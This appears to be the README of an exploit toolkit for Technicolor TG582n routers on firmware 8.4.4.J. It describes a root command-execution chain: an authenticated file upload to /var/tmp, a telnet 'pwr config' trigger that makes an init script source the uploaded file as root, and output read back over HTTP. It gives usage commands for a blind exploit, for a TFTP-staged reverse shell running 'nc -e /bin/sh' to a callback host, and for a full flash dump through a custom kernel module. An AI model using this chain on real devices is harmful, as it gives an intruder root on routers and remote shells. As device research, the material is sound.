# TG582n 8.4.4.J exploitation notes

This directory contains tools for obtaining root on a Technicolor TG582n
running firmware 8.4.4.J through its network interfaces, plus a blind flash
dump workflow. Credentials need to be specified with `--user` / `--password`.

## Vulnerability chain

1. **Web login + arbitrary upload** — the web UI uses a digest-style login at
   `/login.lp`; after authentication, `/backup.lp` provides a token and
   `/restore.lp?id=<id>` accepts a multipart upload. Filenames are written
   under `/tmp`, which is a symlink to `/var/tmp` (tmpfs).
2. **Telnet CLI trigger** — the admin telnet CLI on port 23 accepts
   `pwr config usb-controller=enabled|disabled`. Changing this setting invokes
   `/etc/init.d/usb-host`.
3. **Root command execution** — `/etc/init.d/usb-host` sources
   `/var/tmp/usbhost_state.conf` as root before doing anything else. The
   uploaded state file runs `/var/tmp/rootcmd` as root.
4. **Blind output channel** — the web server exposes `/tmp/router.bin` (the
   same file as `/var/tmp/router.bin`). Root command output or a binary file
   copied there can be fetched over HTTP without needing a shell connection.

The payload sets `ADMIN_STATE=1` and `OPER_STATE=1` so the usb-host script
does not continue normal USB setup after sourcing the state file.

## Tools

### `exploit.py` — blind single-command exploit

Logs in, uploads `/var/tmp/rootcmd` and `/var/tmp/usbhost_state.conf`, logs
into the telnet CLI, detects the current USB controller state and sends the
opposite `pwr config` value to trigger the state file. It then polls
`/tmp/router.bin` until the output markers appear.

```sh
./exploit.py --target 192.168.1.254 --user admin --password '...'
./exploit.py --target 192.168.1.254 --user admin --password '...' --cmd 'id; cat /proc/mtd'
```

No shell or reverse connection is used. HTTP redirects are followed up to
`--max-redirects` (default 3).

### `exploit_reverse.py` — TFTP-staged reverse shell

Uses the same upload/trigger chain, but the state file:

1. Configures the guest Linux `veth0` interface (`--veth-ip`, default
   `192.168.1.123/24`), because the Linux netns has no route by default.
2. Uses BusyBox `tftp` to download the static MIPS `nc` helper from the
   script's built-in TFTP server into `/var/tmp/nc`.
3. Runs `/var/tmp/nc -e /bin/sh <callback-ip> <shell-port>`, connecting back
   to the TCP listener created by the script.

```sh
./build_nc.sh
./exploit_reverse.py --target 192.168.1.254 --user admin --password '...' \
  --callback-ip 192.168.1.64 --tftp-port 6969 --shell-port 4444
```

`nc` is a small static MIPS32 binary built from `nc.c` / `nc_start.S` using
raw Linux 2.6.30 syscalls; it has no libc dependency and avoids MIPS32r2-only
instructions. The TFTP server port defaults to 69; use e.g. `6969` when not
running as root. `--command 'id'` runs one command and exits instead of
starting an interactive relay.

### `dump_flash.py` — blind full-flash dump

Dumps all MTD partitions with `dd if=/dev/mtdblockN ...`, replacing
`/tmp/router.bin` atomically for HTTP download. The CFE area at
`0x000000–0x020000` is not an MTD partition, so the script uploads
`flashdump.ko` and `cfemod`; the module calls the kernel-exported
`bcm_flash_read()` on the raw flash master and copies CFE into a user buffer.
Finally it assembles the 8 MiB image:

```text
0x000000  CFE       0x020000 bytes
0x020000  mtdss     0x020000 bytes
0x040000  userfs    0x070000 bytes
0x0b0000  kernel    0x0d0000 bytes
0x180000  rootfs    0x680000 bytes
```

```sh
./dump_flash.py --target 192.168.1.254 --user admin --password '...'
```

Result: `tg582n-flash-full.bin` (SHA-256
`5833d512c09ae1ae54e37e6517950840ad282813eb912ff3d998b2c3ae9fed73` as dumped).

## Other files

- `flashdump_mod.c` / `flashdump.ko` — raw flash reader module source/binary.
- `cfemod.c` / `cfemod` — static MIPS helper that loads the module and writes
  `/var/tmp/cfe.bin`.
- `nc.c`, `nc_start.S`, `build_nc.sh`, `nc` — reverse-shell helper source and
  compiled binary.
